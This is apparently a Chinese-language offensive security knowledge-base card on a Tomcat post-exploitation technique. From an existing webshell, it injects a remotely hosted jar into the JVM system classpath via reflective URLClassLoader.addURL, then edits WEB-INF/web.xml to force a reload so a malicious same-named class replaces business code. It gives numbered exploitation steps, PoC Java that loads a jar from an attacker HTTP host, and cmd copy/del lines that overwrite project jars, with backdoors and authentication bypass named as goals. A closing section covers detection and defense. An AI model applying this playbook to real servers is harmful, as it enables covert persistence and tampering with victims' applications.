---
id: web-java-classloader-tomcat-hot-override-addurl-webxml-reload
title: Tomcat 不重启覆盖项目类：webshell 反射 URLClassLoader.addURL 把远程 jar 注入系统类路径，改 WEB-INF/web.xml 触发重载让同名类被替换（新版需先让原类从项目 lib 消失再还原）
type: scenario
domain: web
path: web/java/classloader
technique: tomcat-addurl-system-classpath-webxml-reload-class-override
tags:
- java
- tomcat
- classloader
- urlclassloader
- addurl
- classpath-injection
- hot-reload
- webxml
- class-override
- webshell
- post-exploitation
- persistence
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1504
  verified_at: '2026-12-22T04:39:45+08:00'
  notes: '已对照原文全文核对：反射 URLClassLoader.addURL 加入远程 jar 到系统类路径、getURLs 打印、改 WEB-INF/web.xml（WatchedResource）触发重载、Tomcat 9 改用 jar: URL、新版先覆盖 real.jar 让原类消失再还原（先访问 servlet、等待 10-20 秒、可 sleep 半分钟）均与原文一致；原文 7.0.41 及以下与「7.0.5 之后」表述自相矛盾已在卡内如实标注；原文无效果截图、未复现，confidence=medium 合理；原文未给受影响版本区间，未设 affected_versions；cve 为空；dedup 与 related 卡（web.xml jsp-file 映射、SPI、addURL 反序列化、lib 伪装 jar 检测）均非同链；正文无赛事/出处信息'
url: /docs/web/java/classloader/web-java-classloader-tomcat-hot-override-addurl-webxml-reload/
draft: false
kb_aliases:
- Tomcat 不重启覆盖类
- Tomcat 热重载覆盖代码
- URLClassLoader.addURL 系统类路径注入
- 修改 web.xml 触发 Tomcat 重载
- Tomcat 9 jar 协议远程 jar 覆盖
- 覆盖项目 lib 原 jar 让类回落到系统类路径
---

## 一句话结论

已取得 Tomcat 应用的 Java 代码执行能力（webshell）后，可不上传文件、不重启：在应用进程内反射调用 `URLClassLoader.addURL`，把托管在自己 HTTP 服务上的恶意 jar 追加进 JVM 系统类路径，再修改 `WEB-INF/web.xml`（Tomcat 默认 `WatchedResource`）触发 Web 应用重载；重载时若容器从系统类路径解析同名类（作者在 Tomcat 7.0.41 及以下实测成功），恶意类即替换原业务类。新版 Tomcat（作者在 9.0.0.M26 实测）按同样步骤不生效：需先把项目 lib 中的原 jar 覆盖/删除让原类「不存在」，重载后容器回落到系统类路径 jar 的同名类，必要时再还原原 jar（已加载的类不受影响）；Tomcat 9 中 `addURL` 要改用 `jar:http://host/x.jar!/` 形式而非 `URI.toURL()`。

## 原理

- **前置与动机**：拿到 Tomcat 机器后，常规做法是覆盖本地 jar/classes 后等服务器重启再生效，但云上定期重置部署、jar 签名校验、上传 jar 易被发现都会让该做法失效；本手法在已有 webshell 的前提下做到不重启、不落地新文件（远程 jar）地替换类逻辑。
- **运行时改类路径**：JDK 8 的系统类加载器 `ClassLoader.getSystemClassLoader()` 实际是继承 `URLClassLoader` 的 `AppClassLoader`。通过反射取 `URLClassLoader.class.getDeclaredMethod("addURL", URL.class)`、`setAccessible(true)` 后 `invoke`，可把任意 URL 追加进系统类路径。原文示例把 `http://attacker/ahacker.jar` 加入后用 `getURLs()` 打印确认。加完后只要还活着，该 classpath 修改一直存在。
- **触发应用重载**：Tomcat 默认 `conf/context.xml` 含 `<WatchedResource>WEB-INF/web.xml</WatchedResource>`，`WEB-INF/web.xml` 发生变化时 Tomcat 会重新加载该 Web 应用（默认没有对 jar/class 的热部署，但监控 web.xml）。
- **同名类只认先加载者**：类加载器对同一全限定名只会用第一个加载到的类。作者实测：在 Tomcat 7.0.41 及以下，应用重载后系统类路径 jar 里的同名类会被用上，于是远程 jar 中的恶意类替换了原业务类（原文把 `MyName.getName()` 的返回值由 "Jack" 改成 "a hacker" 验证）。更高版本作者按此步骤尝试未成功，猜测重载时优先重新加载项目 lib 下的 jar、系统类路径不再参与（原文未深究）。
- **新版（Tomcat 9.0.0.M26）适配**：
  - 第一步不变（远程 jar 加入系统类路径），但 `new URI(...).toURL()` 不再可用，改用 `new URL("jar:http://host/ahacker.jar!/")`（Java 的 URL 原生支持 jar 协议）。
  - 第二步：用本地任意文件覆盖项目 lib 中的原 jar（如把 `real.jar` 覆盖掉，使原类在项目内「不存在」）。原文说尝试用 Java IO 无法成功删除/修改运行中的 jar，故用 webshell 的命令执行（`del /Y`、`copy /Y`）操作；担心签名可用其它已签名 jar 覆盖。
  - 第三步：改 `WEB-INF/web.xml` 触发重载；第四步：等约 10 到 20 秒重载完成，访问 Servlet 即看到恶意类的输出——重载时项目 lib 找不到原类，容器就找到系统类路径注入 jar 中的同名类。
  - 可先备份原 jar，成功后还原。还原前要先访问一次 Servlet（让类从注入 jar 加载完成；也可以在 JSP 里 `Thread.sleep` 半分钟等重载结束再访问），类加载完成后再恢复原 jar 不影响结果。
- **操作注意**：原文提醒在访问 webshell 前要先访问一下正常 Servlet；若进程启动后一开始就访问 webshell 去改类路径并重载，整个项目似乎会卡住（原文括号猜「dos？」），后面的方法同样要先访问正常 Servlet。
- **为什么成立**：重载会新建 WebappClassLoader 并按类查找顺序解析类；攻击者把恶意 jar 放进系统类路径（类加载委派链的上游）或让原类从项目 lib 消失，都会让解析走到攻击者的同名类，从而改写业务逻辑。

## 触发条件

- 后渗透阶段：已在 Tomcat 应用取得可执行 Java 代码/命令的能力（webshell），且可反射调用 `URLClassLoader.addURL`（JDK 8 一类系统类加载器为 URLClassLoader 的环境）。
- 目标 Tomcat 默认配置带 `<WatchedResource>WEB-INF/web.xml</WatchedResource>`，攻击者可改 `WEB-INF/web.xml`（或可让其变化）→ 触发应用重载。
- 目标能访问攻击者托管的 jar（出网 HTTP；或放在可达位置）；恶意 jar 内有与原业务同名的类。
- 旧版 Tomcat（作者实测 7.0.41 及以下）重载后系统类路径 jar 能覆盖同名类；新版需能用命令覆盖/删除项目 lib 里原 jar，Tomcat 9 下使用 `jar:` URL。
- 操作顺序：先正常访问一次业务 Servlet；否则先访问 webshell 再改类路径重载可能让项目卡住。

## 利用步骤

1. 构造恶意 jar：把原业务类（如 `MyName`）改成恶意实现（直接改返回值验证，或植入后门逻辑），导出 `ahacker.jar`，托管到自己的 HTTP 服务。
2. 先访问一次正常的业务 Servlet（让类/应用初始化完成，避免后面重载卡住）。
3. 通过 webshell 执行 Java 代码：反射 `URLClassLoader.addURL` 把攻击者 jar 的 URL 加入 `ClassLoader.getSystemClassLoader()`；可打印 `getURLs()` 确认。Tomcat 9 用 `jar:http://host/ahacker.jar!/`。
4. 修改 `WEB-INF/web.xml`（任意改动触发监控）让 Tomcat 重载应用。
5. 等约 10 到 20 秒，访问业务 Servlet：若该版本重载后从系统类路径解析同名类，即看到恶意类生效（原文验证：输出由 Jack 变为 a hacker）。
6. 新版 Tomcat 适配：第 3 步后，用命令执行把项目 lib 里的原 jar 覆盖/删除（先备份，如 `copy /Y real.jar real.jar.bak && copy /Y anyfile real.jar` 或 `del /Y real.jar`）让原类消失 → 改 web.xml → 等重载 → 访问 Servlet 加载恶意类（必要时先用 `Thread.sleep` 等重载完成再访问）→ 成功后把原 jar 还原（类已加载，不影响）。
7. 成功后可按同样方式替换任意业务类（修改逻辑、加后门、绕过认证等），直到下次重启/重新部署。

## PoC

原文反射 addURL 的代码（含 `getURLs()` 确认）：

```java
try {
    URI uri = new URI("http://192.168.128.71:8080/ahacker.jar");
    URLClassLoader classLoader = (URLClassLoader) ClassLoader.getSystemClassLoader();
    Method add = URLClassLoader.class.getDeclaredMethod("addURL", new Class[] { URL.class });
    add.setAccessible(true);
    add.invoke(classLoader, uri.toURL());
} catch (Exception exp) {
    exp.printStackTrace();
}
ClassLoader cl = ClassLoader.getSystemClassLoader();
URL[] urls = ((URLClassLoader) cl).getURLs();
for (URL url : urls) {
    out.println(url.getFile());
}
```

Tomcat 9 变体（`jar:` 协议）：

```java
try {
    URL uri = new URL("jar:http://192.168.128.71:8080/ahacker.jar!/");
    URLClassLoader classLoader = (URLClassLoader) ClassLoader.getSystemClassLoader();
    Method add = URLClassLoader.class.getDeclaredMethod("addURL", new Class[] { URL.class });
    add.setAccessible(true);
    add.invoke(classLoader, uri);
} catch (Exception exp) {
    exp.printStackTrace();
}
```

被替换的示例类与调用方（恶意 jar 中同名类把返回值改成 "a hacker"）：

```java
public class MyName {
    public String getName() { return "Jack"; }
}
```

```java
protected void doGet(HttpServletRequest request, HttpServletResponse response)
        throws ServletException, IOException {
    MyName name = new MyName();
    response.getWriter().println(name.getName());
}
```

```text
// 新版适配（webshell 命令执行；原文用 Windows cmd，Java IO 删改 jar 失败）
copy /Y real.jar real.jar.bak        # 备份原 jar
copy /Y tomcat-api.jar real.jar      # 用 lib 中任意其它文件覆盖，让原类从项目 lib 消失
# 修改 WEB-INF/web.xml 触发重载；等待重载后访问 Servlet 确认恶意类已加载
copy /Y real.jar.bak real.jar        # 还原（类已加载，不影响）
```

## 变体与关联

- **全版本通用变体（需上传 jar）**：[[web-java-classloader-tomcat-lib-jar-alphabetical-order-override]]——Tomcat 按文件名排序加载 `WEB-INF/lib/*.jar`，同名类先加载者胜出，上传字母序靠前的 jar 再改 web.xml 重载即可覆盖，无需类路径注入。
- **同类 loading/注入卡**：
  - [[web-java-classloader-urlclassloader-addurl-uploaded-jar-deser-rce]]：同样反射 `URLClassLoader.addURL` 加 classpath，但入口是反序列化 getter、用 `jar:file` 绕过前缀黑名单、靠反序列化加载新类 static 块 RCE；本卡是 webshell 直接反射、远程 jar、靠 web.xml 重载替换已有业务类。
  - [[web-java-classloader-urlclassloader-remote-jar-jsp-oneliner]]：JSP 一句话新建 URLClassLoader 远程加载类，不改系统 classpath、不重载；本卡改系统类路径并借重载覆盖现有类。
  - [[web-java-classloader-jar-filter-class-patch-persistent-memshell]]：改依赖 jar 内字节码原地替换、重启/reload 生效；本卡不修改磁盘原 jar 内容，而是加系统类路径（或先让原类消失）来覆盖。
  - [[web-java-classloader-charsets-jar-bootstrap-overwrite-accept-gbk-rce]]：覆盖 JRE 自带 jar + 触发类加载；本卡是追加系统类路径 URL 或临时让原类消失、由容器重载触发。
  - [[web-java-classloader-servletcontainerinitializer-spi-backdoor]]：往 WEB-INF/lib 放 jar 借 SPI 自动注册后门 Servlet；本卡利用同名类覆盖。
- **边界**：Tomcat 版本行为差异大——作者只在 7.0.41 及以下和 9.0.0.M26 实测（原文另有「7.0.5 之后怎么搞都没成功」的表述，与「7.0.41 及以下成功」有出入，分界版本需按目标实测）；JDK 9+ 系统类加载器不再是 URLClassLoader，反射 `addURL` 不适用；Tomcat 9 不能再用 `new URI(...).toURL()`，须用 `jar:` URL；必须先访问正常 Servlet 再操作，否则可能卡住项目；原 jar 有签名校验、云上定期重建部署时覆盖法失效。原文提到已将该问题报告给 Tomcat 官方，官方回复认为不构成安全漏洞。
- **来源备注**：原文未给效果截图（作者称「效果图也不放了」），7.0.41 与 9.0.0.M26 的成功说法来自作者自述；本卡未在本地复现，故 confidence 记 medium。

## 检测与防御

- **检测**：对 `WEB-INF/web.xml` 与 `WEB-INF/lib/*.jar` 做文件完整性监控（哈希/mtime 变更告警，尤其是非发布期改动/新增 jar）；审计 JVM 内被反射调用的 `URLClassLoader.addURL`/`getSystemClassLoader`（RASP/字节码检测，或看 `getURLs()` 是否出现远程 http URL）；webshell 行为检测（`cmd /c del|copy`、进程创建、JSP 写入）；监控异常重载事件与随后业务输出变化；可疑外连（拉 jar）日志。
- **防御**：最小权限运行 Tomcat，webapp 目录与 web.xml 对运行账号只读并加 FIM（文件完整性监控）；启用 jar 签名验证并把签名校验作为部署门禁；用不可变基础设施/定期重建部署（原文提到云上定期重启重部署能直接让覆盖失效）；及时清除 webshell/修入口；JDK 与 Tomcat 升到新版（JDK 9+ 系统类加载器非 URLClassLoader，强封装减少反射滥用；但仍要防代码执行）；RASP 拦截对 `addURL` 的反射调用与对 web.xml 的写入。
